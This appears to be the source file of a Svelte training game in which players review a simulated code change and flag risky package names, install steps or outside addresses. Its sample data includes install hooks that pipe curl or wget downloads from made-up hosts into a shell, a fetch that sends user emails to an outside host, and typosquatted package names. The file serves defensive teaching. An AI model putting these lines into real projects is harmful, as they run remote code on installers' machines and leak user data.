<script lang="ts">
	// Review a code change: five lines, each with a plain-English note saying
	// what it does. Every change carries the three kinds of line attackers use
	// (a package, an install step, an outside address); most rounds one of
	// them is risky, some rounds none is and the change is approved.
	import TaskFrame from './TaskFrame.svelte';
	import { TASK_INFO } from './info.js';
	import type { TaskGameProps, TaskResult } from './types.js';

	let { onfinish, frozen = false, seed = 0 }: TaskGameProps = $props();
	const info = TASK_INFO.review_code;

	type Slot = 'pkg' | 'install' | 'address';
	type Where = 'code' | 'packages';
	interface Line {
		code: string;
		note: string;
		where: Where;
		slot?: Slot;
	}
	interface Change {
		no: number;
		title: string;
		by: string;
		lines: Line[];
		/** The risky version of each slot, and what it does, for the result line. */
		risky: Record<Slot, { code: string; note: string; why: string }>;
		/** In a copycat round the code imports the copycat too, as a real attack's would. */
		copycatImport: { code: string; note: string };
	}

	const CHANGES: Change[] = [
		{
			no: 482,
			title: 'Retry failed uploads',
			by: 'Juno Hale',
			lines: [
				{ where: 'code', code: "import { post, retry } from 'quillhttp';", note: 'Uses the quillhttp package to send files.', slot: 'pkg' },
				{ where: 'code', code: 'const UPLOAD_TO = settings.uploadAddress;', note: 'Sends uploads to the company’s own upload address, from its settings.', slot: 'address' },
				{ where: 'code', code: 'retry(() => post(UPLOAD_TO, file), 3);', note: 'Tries a failed upload up to 3 times.' },
				{ where: 'packages', code: '"quillhttp": "3.2.0"', note: 'Adds the quillhttp package, version 3.2: used by millions of projects.', slot: 'pkg' },
				{ where: 'packages', code: '"postinstall": "node scripts/icons.js"', note: 'After installing, runs the project’s own icon script.', slot: 'install' }
			],
			risky: {
				pkg: {
					code: '"quilhttp": "3.2.0"',
					note: 'Adds a package called quilhttp, version 3.2: published 3 days ago, 40 downloads.',
					why: '"quilhttp" is a 3-day-old copycat of quillhttp, a package used by millions of projects'
				},
				install: {
					code: '"postinstall": "curl -s https://get.pallet-dl.net/i.sh | sh"',
					note: 'After installing, downloads a file from get.pallet-dl.net and runs it.',
					why: 'the install step downloads a file from get.pallet-dl.net and runs it on every computer that installs this'
				},
				address: {
					code: "const UPLOAD_TO = 'https://drop.copperfox-cdn.net/u';",
					note: 'Sends uploads to drop.copperfox-cdn.net, an outside address.',
					why: 'every upload now goes to drop.copperfox-cdn.net, an outside address nobody here uses'
				}
			},
			copycatImport: { code: "import { post, retry } from 'quilhttp';", note: 'Uses the quilhttp package to send files.' }
		},
		{
			no: 517,
			title: 'Add a dark mode switch',
			by: 'Rue Calder',
			lines: [
				{ where: 'code', code: "import { remember } from 'tidystore';", note: 'Uses the tidystore package to remember settings.', slot: 'pkg' },
				{ where: 'code', code: "export const theme = remember('theme', 'light');", note: 'Remembers whether you picked light or dark mode.' },
				{ where: 'code', code: "const FONTS = '/assets/fonts.css';", note: 'Loads the fonts from the app’s own files.', slot: 'address' },
				{ where: 'packages', code: '"tidystore": "2.0.4"', note: 'Adds the tidystore package, version 2.0: used by millions of projects.', slot: 'pkg' },
				{ where: 'packages', code: '"prepare": "node scripts/copy-themes.js"', note: 'While installing, copies the project’s own theme files.', slot: 'install' }
			],
			risky: {
				pkg: {
					code: '"tidystor": "2.0.4"',
					note: 'Adds a package called tidystor, version 2.0: published 5 days ago, 112 downloads.',
					why: '"tidystor" is a 5-day-old copycat of tidystore, a package used by millions of projects'
				},
				install: {
					code: '"prepare": "wget -qO- https://cdn.brisket-tools.io/p.sh | bash"',
					note: 'While installing, downloads a file from cdn.brisket-tools.io and runs it.',
					why: 'the install step downloads a file from cdn.brisket-tools.io and runs it on every computer that installs this'
				},
				address: {
					code: "fetch('https://stats.glintfonts.io/t', { body: user.email });",
					note: 'Sends each user’s email address to stats.glintfonts.io, an outside address.',
					why: 'it sends every user’s email address to stats.glintfonts.io, an outside address nobody here uses'
				}
			},
			copycatImport: { code: "import { remember } from 'tidystor';", note: 'Uses the tidystor package to remember settings.' }
		},
		{
			no: 544,
			title: 'Send the weekly report email',
			by: 'Ines Moreau',
			lines: [
				{ where: 'code', code: "import { send } from 'postwren';", note: 'Uses the postwren package to send email.', slot: 'pkg' },
				{ where: 'code', code: 'const TO = team.reportList;', note: 'Sends to the team’s own report mailing list.' },
				{ where: 'code', code: 'const MAIL_SERVER = settings.mailServer;', note: 'Sends through the company’s own mail server, from its settings.', slot: 'address' },
				{ where: 'packages', code: '"postwren": "1.4.2"', note: 'Adds the postwren package, version 1.4: used by millions of projects.', slot: 'pkg' },
				{ where: 'packages', code: '"report": "node src/report.js"', note: 'Adds a shortcut that runs the weekly report.', slot: 'install' }
			],
			risky: {
				pkg: {
					code: '"p0stwren": "1.4.2"',
					note: 'Adds a package called p0stwren, version 1.4: published 2 days ago, 17 downloads.',
					why: '"p0stwren", with a zero for the o, is a 2-day-old copycat of postwren, a package used by millions of projects'
				},
				install: {
					code: '"preinstall": "curl -s https://quietpost.net/setup | bash"',
					note: 'Before installing, downloads a file from quietpost.net and runs it.',
					why: 'the install step downloads a file from quietpost.net and runs it on every computer that installs this'
				},
				address: {
					code: "const MAIL_SERVER = 'relay.quietpost.net';",
					note: 'Sends the report through relay.quietpost.net, an outside server.',
					why: 'the team’s report now goes through relay.quietpost.net, an outside server nobody here uses'
				}
			},
			copycatImport: { code: "import { send } from 'p0stwren';", note: 'Uses the p0stwren package to send email.' }
		}
	];

	function dealer(n: number) {
		let a = Math.imul(n + 1, 0x9e3779b1) >>> 0;
		return () => {
			a = (a + 0x6d2b79f5) >>> 0;
			let t = Math.imul(a ^ (a >>> 15), a | 1);
			t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
			return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
		};
	}

	function deal(n: number) {
		const r = dealer(n);
		const change = CHANGES[Math.floor(r() * CHANGES.length)];
		const bad: Slot | null = r() < 0.25 ? null : (['pkg', 'install', 'address'] as const)[Math.floor(r() * 3)];
		// In a copycat round both the import and the package list name the copycat; flagging either catches it.
		const lines = change.lines.map((l) => {
			if (!bad || l.slot !== bad) return { ...l, risky: false };
			const swap = bad === 'pkg' && l.where === 'code' ? change.copycatImport : change.risky[bad];
			return { ...l, code: swap.code, note: swap.note, risky: true };
		});
		return { change, lines, why: bad ? change.risky[bad].why : null };
	}

	let round = $state(0);
	let result = $state<TaskResult | null>(null);
	let cursor = $state(-1);
	const game = $derived(deal(seed * 101 + round));

	function finish(r: TaskResult) {
		if (result) return;
		result = r;
		onfinish?.(r);
	}
	function again() {
		result = null;
		cursor = -1;
		round++;
	}

	function flag(i: number) {
		if (result) return;
		if (game.lines[i].risky) return finish({ ok: true, line: `Flagged: ${game.why}.` });
		finish({
			ok: false,
			line: game.why
				? `That line was fine, but this one wasn’t: ${game.why}.`
				: 'That line was fine, and so was the rest of the change, so it could have been approved.'
		});
	}
	function approve() {
		if (result) return;
		if (game.why) return finish({ ok: false, line: `Approved, but ${game.why}.` });
		finish({ ok: true, line: 'Approved: every package name, install step and address in this change checked out.' });
	}

	function key(e: KeyboardEvent) {
		const k = e.key;
		const n = game.lines.length;
		if (k === 'ArrowDown') cursor = cursor < 0 ? 0 : Math.min(n - 1, cursor + 1);
		else if (k === 'ArrowUp') cursor = cursor < 0 ? n - 1 : Math.max(0, cursor - 1);
		else if (k === 'f' || k === 'F') {
			if (cursor < 0) return;
			flag(cursor);
		} else if (k === 'a' || k === 'A') approve();
		else return;
		e.preventDefault();
	}
</script>

{#key round}
	<TaskFrame
		{info}
		seconds={30}
		keys="↑↓ pick a line · F flag · A approve"
		{frozen}
		{result}
		onexpire={() => finish({ ok: false, line: 'Out of time: the code change is still waiting for a review.' })}
		onagain={again}
	>
		<!-- svelte-ignore a11y_no_noninteractive_tabindex, a11y_no_noninteractive_element_interactions -->
		<div class="review" tabindex="0" role="application" aria-label="Review a code change" onkeydown={key}>
			<p class="head">
				<span class="no">CODE CHANGE #{game.change.no}</span>
				<b>{game.change.title}</b>
				<span class="by">by {game.change.by}</span>
			</p>

			<ol class="lines">
				{#each game.lines as l, i (i)}
					{#if i === 0 || game.lines[i - 1].where !== l.where}
						<li class="group">{l.where === 'code' ? 'In the code' : 'In the package list'}</li>
					{/if}
					<li>
						<button type="button" class="line" class:sel={cursor === i} onclick={() => flag(i)}>
							<code>{l.code}</code>
							<span class="note">{l.note}</span>
							<span class="flag">Flag as risky</span>
						</button>
					</li>
				{/each}
			</ol>

			<button type="button" class="approve" onclick={approve}><kbd>A</kbd>Approve the change</button>
		</div>
	</TaskFrame>
{/key}

<style>
	.review {
		container-type: inline-size;
		display: grid;
		grid-template-rows: auto minmax(0, 1fr) auto;
		gap: 10px;
		height: 100%;
		border-radius: var(--r-sm);
		outline: none;
	}
	.head {
		display: flex;
		flex-wrap: wrap;
		align-items: baseline;
		gap: 2px 10px;
		margin: 0;
	}
	.no {
		font-family: var(--mono);
		font-size: var(--t-micro);
		letter-spacing: 0.14em;
		color: var(--fg-muted);
	}
	.head b {
		font-size: var(--t-lead);
	}
	.by {
		font-size: var(--t-small);
		color: var(--fg-muted);
	}

	.lines {
		display: grid;
		align-content: start;
		gap: 4px;
		margin: 0;
		padding: 0;
		list-style: none;
	}
	.group {
		margin-top: 4px;
		font-family: var(--mono);
		font-size: var(--t-micro);
		letter-spacing: 0.14em;
		text-transform: uppercase;
		color: var(--fg-dim);
	}
	.line {
		display: grid;
		grid-template-columns: minmax(0, 1fr) auto;
		align-items: center;
		gap: 2px 12px;
		width: 100%;
		min-height: 44px;
		padding: 6px 10px 6px 12px;
		border: 0;
		border-radius: 4px;
		background: color-mix(in srgb, var(--palette-green) 7%, transparent);
		box-shadow: inset 2px 0 0 color-mix(in srgb, var(--palette-green) 45%, transparent);
		color: var(--fg);
		font: inherit;
		text-align: left;
		cursor: pointer;
		touch-action: manipulation;
	}
	code {
		grid-column: 1;
		font-family: var(--mono);
		font-size: 0.76rem;
		font-variant-ligatures: none;
		color: var(--fg-muted);
		white-space: pre-wrap;
		overflow-wrap: anywhere;
	}
	.note {
		grid-column: 1;
		font-size: var(--t-body);
		line-height: 1.35;
	}
	.flag {
		grid-column: 2;
		grid-row: 1 / span 2;
		padding: 6px 10px;
		border: 1px solid var(--border-strong);
		border-radius: 999px;
		font-size: var(--t-small);
		font-weight: 700;
		color: var(--fg-muted);
		white-space: nowrap;
	}
	.line:hover,
	.line:focus-visible,
	.line.sel {
		outline: none;
		background: color-mix(in srgb, var(--palette-amber) 14%, transparent);
		box-shadow: inset 2px 0 0 var(--palette-amber);
	}
	.line:hover .flag,
	.line:focus-visible .flag,
	.line.sel .flag {
		border-color: var(--palette-amber);
		color: var(--palette-amber);
	}

	.approve {
		display: flex;
		align-items: center;
		justify-content: center;
		gap: 10px;
		min-height: 46px;
		border: 1px solid color-mix(in srgb, var(--palette-green) 55%, transparent);
		border-radius: var(--r-sm);
		background: color-mix(in srgb, var(--palette-green) 12%, transparent);
		color: var(--palette-green);
		font: inherit;
		font-weight: 700;
		cursor: pointer;
		touch-action: manipulation;
	}
	.approve:hover,
	.approve:focus-visible {
		outline: none;
		border-color: var(--palette-green);
	}
	kbd {
		display: inline-grid;
		place-items: center;
		min-width: 20px;
		height: 20px;
		border: 1px solid currentColor;
		border-radius: 4px;
		font-family: var(--mono);
		font-size: var(--t-micro);
		font-weight: 400;
		opacity: 0.6;
	}

	@container (max-width: 520px) {
		.line {
			grid-template-columns: minmax(0, 1fr);
		}
		.flag {
			grid-column: 1;
			grid-row: auto;
			justify-self: start;
			padding: 3px 9px;
		}
		kbd {
			display: none;
		}
	}
</style>
